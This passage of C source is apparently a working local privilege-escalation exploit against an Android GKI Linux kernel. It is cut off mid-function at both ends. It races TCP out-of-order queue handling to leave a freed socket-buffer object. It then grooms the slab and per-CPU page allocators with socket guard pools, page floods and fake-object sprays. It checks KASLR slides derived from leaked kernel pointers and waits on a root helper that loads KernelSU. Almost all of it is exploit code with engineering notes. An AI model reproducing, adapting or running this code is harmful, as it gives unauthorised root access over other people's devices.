		g_flush_pool[i].tx = -1;
		g_flush_pool[i].rx = -1;
	}
	/* A single listener port is limited by the ephemeral source-port range
	 * (~16k connections); use a new loopback listener per chunk so larger
	 * adaptive guard pools (up to FULL_FLUSH_GUARD_MAX) still establish. */
	(void)one;
	(void)i;
	while (g_flush_pool_count < wanted) {
		unsigned int start = g_flush_pool_count;
		unsigned int end = start + FLUSH_POOL_CHUNK;
		int err;

		if (end > wanted)
			end = wanted;
		err = full_establish_range_parallel(g_flush_pool, start,
						    end, 8);
		if (err != 0)
			return err;
		g_flush_pool_count = end;
	}
	return 0;
}

static void flush_rearm_hook(void)
{
	struct full_exploit_stage *stage = g_flush_stage;
	int return_cpu = sched_getcpu();
	int error_number;
	const char *diag = getenv("FLUSH_DIAG");
	uint64_t t0 = 0, t1 = 0, t2 = 0;

	if (stage == NULL || stage->flush_guards == NULL)
		return;
	/* Keep the fast 4096-guard pool for the first slot so the race
	 * timing/cache state stays close to Stage A.  The pool is grown only
	 * after a whole slot fails to find a root (or after a safe miss), so
	 * early roots pay ~100 ms/attempt instead of ~400 ms/attempt. */
	error_number = pin_current_thread(g_flush_qcpu);
	if (error_number != 0)
		distinct_quarantine("flush guard pin failed", false);
	if (diag && *diag && atoi(diag) != 0) {
		const char *we = getenv("FLUSH_WARM_US");

		if (we != NULL && we[0] != '\0') {
			unsigned long w = strtoul(we, NULL, 0);

			if (w != 0UL)
				busy_wait_us((unsigned int)w);
		}
		t0 = monotonic_ns();
	}
	if (stage->flush_armed) {
		error_number = full_drain_guards(stage->flush_guards, 0U,
						 stage->flush_made);
		if (error_number != 0)
			distinct_quarantine("flush guard per-attempt drain failed",
					    false);
		stage->flush_armed = false;
	}
	if (t0 != 0)
		t1 = monotonic_ns();
	if (stage->flush_made < g_flush_wanted) {
		error_number = ensure_flush_pool(g_flush_wanted);
		if (error_number != 0)
			distinct_quarantine("flush guard pool growth failed", false);
		stage->flush_guards = g_flush_pool;
		stage->flush_made = g_flush_pool_count;
	}
	error_number = full_arm_guards(stage->flush_guards, 0U,
				       stage->flush_made);
	if (error_number != 0)
		distinct_quarantine("flush guard per-attempt arm failed", false);
	stage->flush_armed = true;
	if (t0 != 0) {
		t2 = monotonic_ns();
		fprintf(stderr,
			"FLUSH_REARM guards=%u drain_ms=%.1f arm_ms=%.1f total_ms=%.1f send_ms=%.1f wait_ms=%.1f passes=%llu\n",
			stage->flush_made, (t1 - t0) / 1e6,
			(t2 - t1) / 1e6, (t2 - t0) / 1e6,
			g_full_arm_send_last_ns / 1e6,
			g_full_arm_wait_last_ns / 1e6,
			g_full_wait_passes_last);
	}
	if (return_cpu >= 0) {
		error_number = pin_current_thread(return_cpu);
		if (error_number != 0)
			distinct_quarantine("flush guard restore pin failed", false);
	}
}

/* ------------------------------------------------ q_cpu PCP order-0 flood
 *
 * The reverse post-guard drain discards ~47 order-2 skbuff_fclone_cache
 * slab pages on q_cpu.  When such a page comes from a MOVABLE pageblock,
 * free_unref_page_commit() queues it on q_cpu's PCP list 9 (order-2
 * MOVABLE), while the kmalloc-512 fake spray allocates order-2 UNMOVABLE
 * pages (list 8).  A stale page trapped on list 9 is invisible to the
 * spray until the whole PCP is drained; the 2166-page PCP high watermark
 * is almost never reached by the ~190 pages the drain itself frees, so
 * the stale object stays unfilled and rb_next() reads the SLUB freelist
 * pointer (panic observed 2026-12-22 11:01 with fast15).
 *
 * On this kernel (6.6.139 Android GKI) frees of order 1..3 take an
 * immediate full-PCP drain path -- free_pcppages_bulk(zone, pcp->count,
 * pcp, pindex) -- whenever pcp->free_factor is non-zero, and free_factor
 * is raised by the normal order-0 overflow path.  Faulting then unmapping
 * a private anonymous mapping of PCP_FLOOD_PAGES pages on q_cpu immediately
 * before the reverse drain pushes >high order-0 frees through
 * free_unref_page_commit(), escalating free_factor to its maximum while
 * leaving pcp->count below high.  The first order-2 slab discard in the
 * reverse drain then force-drains every PCP list, flushing the stale slab
 * page to buddy where the full q_cpu kmalloc-512 spray picks it up through
 * the UNMOVABLE/MOVABLE fallback path.  Deterministic, no pageblock
 * migratetype or alignment timing assumption. */
#define PCP_FLOOD_PAGES_DEFAULT 4096UL
static int pcp_flood_qcpu(unsigned long *pages_out)
{
	unsigned long pages = PCP_FLOOD_PAGES_DEFAULT;
	const char *e = getenv("PCP_FLOOD_PAGES");
	unsigned char *area;
	size_t length, off;
	int err;

	if (e != NULL && e[0] != '\0') {
		unsigned long v = strtoul(e, NULL, 0);

		if (v == 0) {
			if (pages_out != NULL)
				*pages_out = 0;
			return 0;
		}
		if (v <= 16384UL)
			pages = v;
	}
	length = (size_t)pages * 4096U;
	area = mmap(NULL, length, PROT_READ | PROT_WRITE,
		    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (area == MAP_FAILED)
		return errno != 0 ? errno : ENOMEM;
	(void)madvise(area, length, MADV_NOHUGEPAGE);
	for (off = 0; off < length; off += 4096U)
		area[off] = 0x5a;
	err = munmap(area, length) != 0 ? errno : 0;
	if (pages_out != NULL)
		*pages_out = pages;
	return err;
}

static bool full_run_cmsg_stage(struct full_exploit_stage *stage,
				unsigned int port_slot,
				const struct distinct_config *base_config,
				const struct sock_filter *filter,
				int old_cpu, int morph_cpu, int v_cpu, int q_cpu,
				struct predrain_ctx *predrain)
{
	struct distinct_config config = *base_config;
	struct sockaddr_in address;
	struct sockaddr unspecified = { .sa_family = AF_UNSPEC };
	struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
	int reclaim_cpus[FULL_RECLAIM_CPU_COUNT] = { q_cpu, v_cpu, morph_cpu, old_cpu };
	struct slabinfo_stat fclone_pre, fclone_post, k512_pre, k512_post;
	bool have_fclone_pre = false, have_fclone_post = false;
	bool have_k512_pre = false;
	unsigned int i;
	unsigned long pcp_flood_pages = 0;
	int pcp_flood_rc = 0;
	pthread_t pre_tids[SPRAY_PRE_THREADS];
	struct spray_pre_arg pre_args[SPRAY_PRE_THREADS];
	int pre_created[SPRAY_PRE_THREADS];
	unsigned int pre_n = 0;
	int pre_async_error = 0;
	int error_number;

	memset(&fclone_pre, 0, sizeof(fclone_pre));
	memset(&fclone_post, 0, sizeof(fclone_post));
	memset(&k512_pre, 0, sizeof(k512_pre));
	memset(&k512_post, 0, sizeof(k512_post));
	g_slab_gate_verdict = -1;
	full_init_exploit_stage(stage);
	TMARK_SLOT("stage_entry", port_slot);
	config.attempts = FULL_GATE_ATTEMPTS_PER_STAGE;
	{
		const char *ge = getenv("GATE_ATTEMPTS");
		unsigned long gv;

		if (ge && (gv = strtoul(ge, NULL, 0)) >= 1 &&
		    gv <= DISTINCT_MAX_ATTEMPTS)
			config.attempts = (unsigned int)gv;
	}
	config.port_offset = full_stage_port_offset(true, port_slot);
	stage->guards = calloc(FULL_GUARD_COUNT, sizeof(*stage->guards));
	if (stage->guards == NULL)
		distinct_quarantine("guard descriptor allocation failed", false);
	for (i = 0; i < FULL_GUARD_COUNT; i++) {
		stage->guards[i].tx = -1;
		stage->guards[i].rx = -1;
	}
	(void)address;
	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("guard CPU migration failed", false);
	error_number = full_establish_range_parallel(stage->guards, 0U,
						     FULL_GUARD_COUNT, 8);
	if (error_number != 0)
		distinct_quarantine("guard pair allocation failed", false);
	stage->pairs_made = FULL_GUARD_COUNT;
	TMARK_SLOT("stage_guards", port_slot);
	error_number = ensure_flush_pool(g_flush_wanted);
	if (error_number != 0)
		distinct_quarantine("flush guard pool allocation failed", false);
	stage->flush_guards = g_flush_pool;
	stage->flush_made = g_flush_pool_count;
	stage->flush_armed = false;
	TMARK_SLOT("stage_pool", port_slot);
	error_number = full_arm_guards(stage->guards, 0U, FULL_FIRST_DRAIN_COUNT);
	if (error_number != 0)
		distinct_quarantine("Q prime-guard arm failed", false);
	for (i = 0; i < FULL_RECLAIM_CPU_COUNT; i++) {
		unsigned int first_guard = FULL_PRE_GUARD_COUNT -
			(i + 1U) * FULL_RECLAIM_GUARDS_PER_CPU;
		unsigned int end_guard = first_guard + FULL_RECLAIM_GUARDS_PER_CPU;

		error_number = pin_current_thread(reclaim_cpus[i]);
		if (error_number != 0)
			distinct_quarantine("reserved guard-arm CPU migration failed", false);
		error_number = full_arm_guards(stage->guards, first_guard, end_guard);
		if (error_number != 0)
			distinct_quarantine("reserved guard arm failed", false);
	}
	stage->pre_armed = true;
	TMARK_SLOT("stage_pre_armed", port_slot);
	error_number = predrain_topup_persistent(predrain, reclaim_cpus,
						 FULL_RECLAIM_CPU_COUNT);
	if (error_number != 0) {
		full_cleanup_safe_final_gate_miss(stage, old_cpu, morph_cpu, v_cpu,
						  q_cpu, false);
		return false;
	}
	TMARK_SLOT("stage_topup", port_slot);
	/* Pre-stage the decoy fclone pool while no stale object exists yet.
	 * Its L segments are armed only after the race hazard is confirmed
	 * (before close(q_fd)), and its B segments after the primary spray. */
	if (decoy_enabled()) {
		int hcpu = decoy_pick_cpu(old_cpu, morph_cpu, v_cpu, q_cpu);
		unsigned int dc;

		error_number = pin_current_thread(hcpu);
		if (error_number != 0)
			distinct_quarantine("decoy prepare CPU migration failed",
					    false);
		dc = decoy_prepare(&stage->decoys, filter);
		fprintf(stderr,
			"DECOY_PREPARE stage=BC slot=%u pairs=%u cpu=%d\n",
			port_slot, dc, hcpu);
		error_number = pin_current_thread(q_cpu);
		if (error_number != 0)
			distinct_quarantine("decoy prepare restore CPU failed",
					    false);
		if (dc == 0) {
			full_cleanup_safe_final_gate_miss(stage, old_cpu,
							  morph_cpu, v_cpu,
							  q_cpu, false);
			return false;
		}
	}
	TMARK_SLOT("stage_decoy_prepared", port_slot);
	/* Arm the clean-fill guards on q_cpu before every race attempt via
	 * flush_rearm_hook, so each attempt's skbs start from a fresh slab
	 * holding only our guard skbs (no retained skbs from earlier failed
	 * attempts in the same stage). */
	g_flush_stage = stage;
	g_flush_qcpu = q_cpu;
	distinct_dual_flush_hook = flush_rearm_hook;
	if (time_diag_enabled())
		fprintf(stderr, "TMARK stage_race_begin_%u ns=%llu\n",
			port_slot, (unsigned long long)monotonic_ns());

	error_number = distinct_run_dual_race(&config, filter, old_cpu, morph_cpu,
					      v_cpu, q_cpu, &stage->race);
	distinct_dual_flush_hook = NULL;
	g_flush_stage = NULL;
	if (error_number != 0) {
		decoy_discard(&stage->decoys);
		full_cleanup_safe_final_gate_miss(stage, old_cpu, morph_cpu, v_cpu,
						  q_cpu, false);
		if (stopping())
			distinct_quarantine("deadline during final gate", false);
		return false;
	}
	if (!stage->race.hazardous) {
		/* distinct_run_dual_race returns 0 only on hazardous root; treat
		 * a non-hazardous success defensively as a safe miss. */
		decoy_discard(&stage->decoys);
		full_cleanup_safe_final_gate_miss(stage, old_cpu, morph_cpu, v_cpu,
						  q_cpu, false);
		return false;
	}
	stage->gate = true;
	fprintf(stderr, "FINALMARK root slot=%u\n", port_slot);
	TMARK_SLOT("stage_root", port_slot);

	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("post-guard CPU migration failed", false);
	error_number = full_arm_guards(stage->guards, FULL_PRE_GUARD_COUNT, FULL_GUARD_COUNT);
	if (error_number != 0)
		distinct_quarantine("post-guard arm failed", false);
	stage->post_armed = true;
	TMARK_SLOT("stage_post_armed", port_slot);

	/* Arm the decoy gap 'L' segments before any guard/slot is freed, on
	 * CPUs other than q_cpu so q_cpu's active slab is untouched.  This
	 * matches the proven upstream Stage B ordering: L allocations cannot
	 * steal the stale slot or a reclaimed fclone page on q_cpu, and B is
	 * sent only after spray0 has had its chance at the stale fclone slab
	 * page. */
	if (stage->decoys.count != 0) {
		unsigned int ds = decoy_arm_l(&stage->decoys, q_cpu);

		fprintf(stderr, "DECOY_ARM_L stage=BC slot=%u sent=%u\n",
			port_slot, ds);
	}
	/* Start the pre-drain fake txopt spray on spare CPUs so it overlaps
	 * the early guard drains instead of delaying the post-arm/close path
	 * (a long gap between decoy L and decoy B would hit TCP's RTO and
	 * cause DECOY_INCOMPLETE).  Joined before pcp_flood/drain below. */
	{
		int spare[SPRAY_PRE_THREADS];
		unsigned int ns = 0, k;
		int c;

		for (c = 0; c < 8 && ns < SPRAY_PRE_THREADS; c++) {
			if (c == q_cpu || c == v_cpu || c == morph_cpu ||
			    c == old_cpu)
				continue;
			spare[ns++] = c;
		}
		if (ns == 0U) {
			for (k = 1; k < FULL_RECLAIM_CPU_COUNT; k++)
				spare[ns++] = reclaim_cpus[k];
		}
		if (ns == 0U)
			spare[ns++] = q_cpu;
		for (k = 0; k < ns; k++) {
			memset(&pre_args[k], 0, sizeof(pre_args[k]));
			pre_args[k].start = (unsigned int)
				((unsigned long long)SPRAY_PRE_DRAIN_COUNT * k / ns);
			pre_args[k].end = (unsigned int)
				((unsigned long long)SPRAY_PRE_DRAIN_COUNT * (k + 1U) / ns);
			pre_args[k].cpu = spare[k];
			pre_created[k] = pthread_create(&pre_tids[k], NULL,
							spray_pre_worker,
							&pre_args[k]) == 0;
			if (!pre_created[k])
				spray_pre_worker(&pre_args[k]);
		}
		pre_n = ns;
		fprintf(stderr, "SPRAY_PRE_START workers=%u threads=%u\n",
			SPRAY_PRE_DRAIN_COUNT, pre_n);
	}
	/* Baseline for the slab gate is read after the post-gate guards and
	 * decoy L allocations are live, so the comparison with fclone_post
	 * (after the drains and spray0) measures only what the guard drains
	 * and Q/old teardown actually released. */
	if (slabinfo_read("skbuff_fclone_cache", &fclone_pre) == 0)
		have_fclone_pre = true;

	/* Abort the old lane socket early: its peer-side child on the victim
	 * can still hold a live OOO skb in the target fclone slab, and that
	 * object must be released before the final post-gate drain empties the
	 * stale slab. */
	if (stage->race.old_fd >= 0) {
		if (setsockopt(stage->race.old_fd, SOL_SOCKET, SO_LINGER,
			       &abortive, sizeof(abortive)) != 0)
			distinct_quarantine("final old linger setup failed",
					    false);
		(void)close(stage->race.old_fd);
		stage->race.old_fd = -1;
	}
	/* The morphed victim no longer accepts (accept4 returns EINVAL), so
	 * there is no accept queue to drain here; closing old_fd above drops
	 * the peer-side child directly. */

	/* Close Q immediately after arming the decoy L segments and the
	 * post-gate guards.  Keeping Q open through the guard drains leaves
	 * its unacked data (and TCP retransmit timer) alive while the victim
	 * OOO root still points at freed/reclaimed nodes; a retransmitted
	 * segment can then run tcp_data_queue_ofo()/tcp_ofo_queue() on the
	 * stale tree and overwrite out_of_order_queue.rb_node with bogus
	 * data.  The post-gate guards already keep Q's stale slab non-empty,
	 * so closing Q here still defers the slab page discard until the
	 * reverse post-gate drain below. */
	if (setsockopt(stage->race.q_fd, SOL_SOCKET, SO_LINGER, &abortive,
		       sizeof(abortive)) != 0)
		distinct_quarantine("final Q linger setup failed", false);
	if (close(stage->race.q_fd) != 0) {
		stage->race.q_fd = -1;
		distinct_quarantine("final Q close failed", false);
	}
	stage->race.q_fd = -1;
	stage->q_freed = true;

	error_number = full_drain_guards(stage->guards, 0U, FULL_FIRST_DRAIN_COUNT);
	if (error_number != 0)
		distinct_quarantine("first 448 guard drain failed", false);
	/* Free the clean-fill guards on q_cpu; the stale node's slab still
	 * holds live post-gate guards, so its page cannot be discarded yet. */
	if (stage->flush_armed) {
		error_number = full_wait_guards_held(stage->flush_guards, 0U,
						     stage->flush_made);
		if (error_number != 0)
			distinct_quarantine("flush guard ack wait failed", false);
		error_number = full_drain_flush_guards_spread(
			stage->flush_guards, stage->flush_made, q_cpu,
			&reclaim_cpus[1], FULL_RECLAIM_CPU_COUNT - 1U);
		if (error_number != 0)
			distinct_quarantine("flush guard drain failed", false);
		stage->flush_armed = false;
	}
	/* Drain the reserved pre-guards (older slabs, no stale node); their
	 * freed pages land below the stale page in the PCP order-2 list. */
	error_number = full_reclaim_reserved_guards(stage->guards, reclaim_cpus);
	if (error_number != 0)
		distinct_quarantine("reserved guard reclaim failed", false);
	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("post-gate drain CPU migration failed", false);
	if (slabinfo_read("kmalloc-512", &k512_pre) == 0)
		have_k512_pre = true;

	/* Join the pre-drain txopt spray workers started after decoy L was
	 * armed.  This should already be complete (it overlapped the early
	 * guard drains); it has drained existing free order-2 blocks and
	 * filled them with fake objects so the stale slab page freed by the
	 * reverse drain lands near the top of a shallow free list. */
	{
		unsigned int k;

		for (k = 0; k < pre_n; k++) {
			if (pre_created[k])
				(void)pthread_join(pre_tids[k], NULL);
			if (pre_async_error == 0 && pre_args[k].error != 0)
				pre_async_error = pre_args[k].error;
		}
		if (pre_async_error != 0) {
			fprintf(stderr, "SPRAY_PRE_FIRE_FAILED errno=%d\n",
				pre_async_error);
			distinct_quarantine("pre-drain spray fire failed",
					    false);
		}
		TMARK_SLOT("stage_prespray", port_slot);
		fprintf(stderr, "SPRAY_PRE_FIRED workers=%u\n",
			SPRAY_PRE_DRAIN_COUNT);
	}

	/* Last action before the reverse drain: flood q_cpu's PCP with
	 * order-0 frees so free_factor is raised and the next order-2 slab
	 * discard force-drains the PCP (see pcp_flood_qcpu).  No PCP
	 * allocation may run between this and the first slab discard or
	 * free_factor would decay. */
	pcp_flood_rc = pcp_flood_qcpu(&pcp_flood_pages);

	/* Drain the post-gate guards in REVERSE allocation order on q_cpu.
	 * The stale node's slab owns the earliest post-gate guard indices, so
	 * its guards are the very last objects freed; the slab then empties
	 * and discard_slab() pushes its order-2 page onto q_cpu's PCP list
	 * head immediately before the q_cpu kmalloc-512 spray below. */
	error_number = full_drain_guards_reverse(stage->guards,
						 FULL_PRE_GUARD_COUNT,
						 FULL_GUARD_COUNT);
	if (error_number != 0)
		distinct_quarantine("Q bulk guard drain failed", false);
	stage->guards_drained = true;

	{
		const char *ps = getenv("PRE_SPRAY_SLEEP_US");

		if (ps && ps[0]) {
			useconds_t delay_us =
				(useconds_t)strtoul(ps, NULL, 0);

			if (delay_us != 0)
				usleep(delay_us);
		}
	}

	/* Dispatch the q_cpu kmalloc-512 slabs FIRST, with no other syscall
	 * between the final guard drain and the first setsockopt: the page
	 * freed last by the drain is at the head of q_cpu's order-2 PCP list
	 * and the first new kmalloc-512 slab allocation consumes it. */
	error_number = spray_fire_qcpu_range(SPRAY_PRE_DRAIN_COUNT,
					     SPRAY_TOTAL);
	if (error_number != 0) {
		fprintf(stderr, "SPRAY_FIRE_FAILED errno=%d\n", error_number);
		distinct_quarantine("spray fire failed", false);
	}
	TMARK_SLOT("stage_spray0", port_slot);
	if (slabinfo_read("skbuff_fclone_cache", &fclone_post) == 0)
		have_fclone_post = true;

	/* The whole prepared spray was already applied on q_cpu above, so no
	 * other per-CPU spray runs here. */
	stage->sprayed = true;
	fprintf(stderr, "SPRAY_FIRED workers=%u\n", SPRAY_TOTAL);
	fprintf(stderr, "PCP_FLOOD rc=%d pages=%lu\n", pcp_flood_rc,
		pcp_flood_pages);
	TMARK_SLOT("stage_sprayed", port_slot);

	/* Second-layer fake spray: 128 MiB of anonymous pages filled with the
	 * same fake 512-byte fclone object on every page-fault allocation. */
	{
		unsigned long anon_mb = 0;
		int anon_rc = anon_fake_spray(&anon_mb);

		fprintf(stderr, "ANON_FAKE_SPRAY mb=%lu rc=%d\n", anon_mb,
			anon_rc);
		if (anon_rc != 0)
			fprintf(stderr, "ANON_FAKE_SPRAY_FAIL errno=%d\n",
				anon_rc);
		TMARK_SLOT("stage_anon_spray", port_slot);
	}

	/* Safety layer: after the primary spray decided the stale page's
	 * fate, fill every remaining free fclone object with a live single-
	 * node OOO B skb.  If the primary missed the stale slot, the purge
	 * below finds a valid rbtree leaf instead of a freed SLUB object. */
	if (stage->decoys.count != 0) {
		unsigned int ds = decoy_fire_b(&stage->decoys, q_cpu);

		fprintf(stderr,
			"DECOY_FIRE stage=BC slot=%u pairs=%u sent=%u ooo=%u incomplete=%d incomplete_n=%u\n",
			port_slot, stage->decoys.count, ds,
			stage->decoys.ooo, stage->decoys.incomplete ? 1 : 0,
			stage->decoys.incomplete_count);
		fprintf(stderr, "DECOY_DIAG stage=BC err_pairs=%u\n",
			stage->decoys.err_pairs);
		TMARK_SLOT("stage_decoy_fired", port_slot);
		if (stage->decoys.incomplete) {
			fprintf(stderr,
				"DECOY_INCOMPLETE slot=%u incomplete=%u; abandoning victim without purge\n",
				port_slot, stage->decoys.incomplete_count);
			decoy_park(&stage->decoys);
			bump_flush_pool();
			diag_abandon_after_spray_miss(stage);
			/* No purge happened: keep the intact spray pool active
			 * for the next attempt instead of retiring another 98k
			 * descriptors and exhausting RLIMIT_NOFILE. */
			return false;
		}
	}

	/* Purge the victim on q_cpu, where the stale slot's slab was
	 * groomed, and restore the affinity the stage expects. */
	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("pre-purge CPU migration failed", false);

	/* Count-level diagnostics only (never gate the purge on them). */
	if (have_fclone_pre || have_fclone_post || have_k512_pre) {
		bool have_k512_post = slabinfo_read("kmalloc-512",
						    &k512_post) == 0;
		bool fclone_dropped = false;
		bool k512_grew = false;
		int ok = 0;

		if (have_fclone_pre && have_fclone_post) {
			fclone_dropped =
				fclone_post.slabs < fclone_pre.slabs ||
				(fclone_pre.objperslab != 0 &&
				 fclone_post.num_objs + fclone_pre.objperslab <=
				 fclone_pre.num_objs);
		}
		if (have_k512_pre && have_k512_post) {
			k512_grew = k512_post.slabs > k512_pre.slabs &&
				k512_post.active_objs > k512_pre.active_objs;
		}
		if (have_fclone_pre && have_fclone_post &&
		    have_k512_pre && have_k512_post &&
		    fclone_dropped && k512_grew)
			ok = 1;
		g_slab_gate_verdict = ok;
		fprintf(stderr,
			"SLABGATE slot=%u attempt=%u fclone_pre=%s/%lu/%lu/%lu fclone_post=%s/%lu/%lu/%lu k512_pre=%s/%lu/%lu/%lu k512_post=%s/%lu/%lu/%lu dropped=%d grew=%d verdict=%s\n",
			port_slot, stage->race.attempt,
			have_fclone_pre ? "ok" : "na",
			fclone_pre.active_objs, fclone_pre.num_objs,
			fclone_pre.slabs,
			have_fclone_post ? "ok" : "na",
			fclone_post.active_objs, fclone_post.num_objs,
			fclone_post.slabs,
			have_k512_pre ? "ok" : "na",
			k512_pre.active_objs, k512_pre.num_objs, k512_pre.slabs,
			have_k512_post ? "ok" : "na",
			k512_post.active_objs, k512_post.num_objs,
			k512_post.slabs,
			fclone_dropped ? 1 : 0, k512_grew ? 1 : 0,
			ok ? "OK" : "MISS");
	}

	{
		int vr = diag_prepurge(stage->race.victim_fd,
				       port_slot >= 11U ? 1 : 0, port_slot,
				       stage->race.attempt);

		if (vr == 0) {
			fprintf(stderr,
				"VERIFY_MISS slot=%u attempt=%u; abandoning victim without purge\n",
				port_slot, stage->race.attempt);
			/* The victim was not purged, so a decoy skb may still
			 * be referenced by the abandoned victim's stale OOO
			 * root.  Park the decoy sockets in the keepers instead
			 * of closing a potentially dangling decoy rx tree. */
			decoy_park(&stage->decoys);
			bump_flush_pool();
			diag_abandon_after_spray_miss(stage);
			/* No purge consumed any fake object: keep the same
			 * spray pool active for the next attempt. */
			return false;
		}
		if (vr < 0) {
			decoy_park(&stage->decoys);
			pause_retain("verify_error");
		}
		if (vr == 2) {
			fprintf(stderr,
				"VERIFY_REQUIRED slot=%u attempt=%u; refusing unverified purge\n",
				port_slot, stage->race.attempt);
			decoy_park(&stage->decoys);
			pause_retain("verify_required");
		}
	}

	if (connect(stage->race.victim_fd, &unspecified, sizeof(unspecified)) != 0)
		distinct_quarantine("final natural V stale purge failed", false);
	stage->stale_purged = true;
	anon_fake_spray_release();
	TMARK_SLOT("stage_purged", port_slot);
	close_stage_guards(stage);
	TMARK_SLOT("stage_closed", port_slot);
	return true;
}

/* ------------------------------------------------------------------ main */

static void release_safe_pools(void)
{
	unsigned int i;

	distinct_storm_cleanup();
	predrain_destroy(&g_persistent_drain);
	spray_close_all();
	/* Priming pairs are ordinary loopback TCP sockets used to keep the
	 * primed fclone slab populated during a race attempt; they are safe
	 * to close once the process is parking for good. */
	prime_slab_release();
	if (g_flush_pool != NULL) {
		for (i = 0; i < g_flush_pool_count; i++) {
			if (g_flush_pool[i].tx >= 0)
				(void)close(g_flush_pool[i].tx);
			if (g_flush_pool[i].rx >= 0)
				(void)close(g_flush_pool[i].rx);
			g_flush_pool[i].tx = -1;
			g_flush_pool[i].rx = -1;
		}
		free(g_flush_pool);
		g_flush_pool = NULL;
		g_flush_pool_count = 0;
	}
	if (kept_drain_fds != NULL) {
		for (i = 0; i < kept_drain_count; i++)
			if (kept_drain_fds[i] >= 0)
				(void)close(kept_drain_fds[i]);
		free(kept_drain_fds);
		kept_drain_fds = NULL;
		kept_drain_count = 0;
		kept_drain_cap = 0;
	}
}

static void pause_retain(const char *why)
{
	/* Release harmless fd/slab pools before parking forever; keep only
	 * hazardous race descriptors open so no dangling OOO tree is purged. */
	release_safe_pools();
	fprintf(stderr, "PAUSE_RETAIN %s\n", why);
	fflush(NULL);
	for (;;) {
		(void)signal(SIGHUP, SIG_IGN);
		(void)signal(SIGINT, SIG_IGN);
		(void)signal(SIGQUIT, SIG_IGN);
		(void)signal(SIGTERM, SIG_IGN);
		(void)signal(SIGALRM, SIG_IGN);
		(void)signal(SIGUSR1, SIG_IGN);
		(void)signal(SIGUSR2, SIG_IGN);
		(void)signal(SIGPIPE, SIG_IGN);
		(void)signal(SIGXCPU, SIG_IGN);
		(void)signal(SIGXFSZ, SIG_IGN);
		pause();
	}
}

static void wait_for_marker_or_pause(const char *path, unsigned int seconds)
{
	unsigned int i;
	unsigned int loops = seconds * 5U;

	for (i = 0; i < loops; i++) {
		if (access(path, R_OK) == 0)
			return;
		usleep(200000);
	}
	fprintf(stderr, "GATE_TIMEOUT %s\n", path);
	pause_retain("gate_timeout");
}

static int marker_contains(const char *path, const char *needle)
{
	FILE *f = fopen(path, "re");
	char line[2048];
	int found = 0;

	if (f == NULL)
		return 0;
	while (fgets(line, sizeof(line), f) != NULL) {
		if (strstr(line, needle) != NULL) {
			found = 1;
			break;
		}
	}
	fclose(f);
	return found;
}

static pid_t marker_helper_pid(const char *path)
{
	FILE *f = fopen(path, "re");
	char line[512];
	pid_t pid = -1;

	if (f == NULL)
		return -1;
	while (fgets(line, sizeof(line), f) != NULL) {
		int p = -1;

		if (sscanf(line, "KSU_HELPER_START pid=%d", &p) == 1 &&
		    p > 0) {
			pid = (pid_t)p;
			break;
		}
	}
	fclose(f);
	return pid;
}

/* A helper still running is uid 0 while we run as the app uid, so kill(0)
 * returns EPERM; ESRCH means it exited and was reaped by kthreadd. */
static int helper_process_alive(pid_t pid)
{
	if (pid <= 0)
		return 1;
	if (kill(pid, 0) == 0)
		return 1;
	return errno != ESRCH;
}

/* The helper creates the marker at startup and only finishes the KernelSU
 * late-load later.  Loading kernelsu.ko switches SELinux to enforcing,
 * which can deny the u:r:kernel:s0 helper further writes to the app-private
 * marker, leaving it truncated after LATE_LOAD_BEGIN even though the helper
 * finished.  Wait for the terminal line, or for the helper PID to exit
 * after late-load started; the caller then infers late-load success from
 * the enforcing state. */
static int wait_for_helper_done(const char *path, unsigned int seconds)
{
	unsigned int i;
	unsigned int loops = seconds * 5U;
	pid_t pid = -1;

	for (i = 0; i < loops; i++) {
		if (marker_contains(path, "KSU_HELPER_DONE") ||
		    marker_contains(path, "RESULT=KSUD_MISSING"))
			return 0;
		if (pid < 0)
			pid = marker_helper_pid(path);
		if (pid > 0 && marker_contains(path, "LATE_LOAD_BEGIN") &&
		    !helper_process_alive(pid)) {
			fprintf(stderr,
				"UMH_HELPER_EXITED_EARLY pid=%d marker=%s (checking enforce)\n",
				(int)pid, path);
			return 1;
		}
		usleep(200000);
	}
	fprintf(stderr, "GATE_TIMEOUT helper_done %s\n", path);
	return -1;
}

static int run_selftest(const char *helper_path, const char *marker_path)
{
	struct predrain_ctx pc;
	int cpus[FULL_RECLAIM_CPU_COUNT] = { 0, 1, 2, 3 };
	uint64_t P = 0xffffff8000123000ULL;
	int rc;

	raise_nofile_limit();
	fprintf(stderr, "SELFTEST begin workers=%u\n", SPRAY_TOTAL);
	{
		/* Sampled from the 6.18.21 PYB110 fix26 leak log:
		 * w0=0xfffffffeeb9f00c0 w1=0x100000000
		 * w2=0xffffffd55dc17888 -> slide=0x14dc800000. */
		uint64_t sl = 0;
		uint64_t ops = g_prof.sym_user_page_pipe_buf_ops;
		uint64_t base = g_prof.sym_anon_pipe_buf_ops;

		if (!distinct_validate_slide(g_prof.sym_user_page_pipe_buf_ops +
					     UINT64_C(0x14dc800000), &sl) ||
		    sl != UINT64_C(0x14dc800000)) {
			fprintf(stderr, "SELFTEST slide sample accepted? failed\n");
			return 1;
		}
		if (distinct_validate_slide(ops + g_prof.slide_min - g_prof.slide_align, &sl) ||
		    distinct_validate_slide(ops + g_prof.slide_min + 0x1000, &sl) ||
		    distinct_validate_slide(ops + g_prof.slide_max, &sl)) {
			fprintf(stderr, "SELFTEST slide bounds check failed\n");
			return 1;
		}
		/* The pre-adaptation code used the anon ops address as base
		 * when vmsplice was in use; that must now be rejected. */
		(void)base;
	}
	{
		unsigned int ai;
		uint32_t addr;

		for (ai = 0; ai < 4U; ai++) {
			addr = ntohl(decoy_alias_addr(ai));
			if ((addr & 0xffffff00U) != 0x7f000000U ||
			    (addr & 0xffU) < 2U || (addr & 0xffU) > 250U) {
				fprintf(stderr,
					"SELFTEST decoy alias invalid=0x%08x\n",
					addr);
				return 1;
			}
		}
	}
	memset(&pc, 0, sizeof(pc));
	rc = predrain_prepare(&pc);
	if (rc) {
		fprintf(stderr, "SELFTEST predrain_prepare rc=%d\n", rc);
		return 1;
	}
	rc = predrain_topup(&pc);
	predrain_destroy(&pc);
	if (rc) {
		fprintf(stderr, "SELFTEST predrain_topup rc=%d\n", rc);
		return 1;
	}
	rc = build_fake_ctl(0, 0, P);
	if (rc) {
